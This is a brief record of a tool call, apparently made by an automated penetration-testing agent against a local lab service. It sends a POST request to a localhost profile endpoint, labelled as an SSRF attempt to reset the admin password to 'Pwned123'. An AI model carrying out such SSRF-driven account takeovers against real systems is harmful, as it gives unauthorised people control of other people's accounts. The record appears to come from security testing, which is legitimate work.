# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, observe img src filename and response content; if 'Password reset successfully' appears as new file then admin password reset to Pwned123 confirmed","directly_call_identifier":"ssrf_http_reset_password_encoded","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32807/profile"}}
```

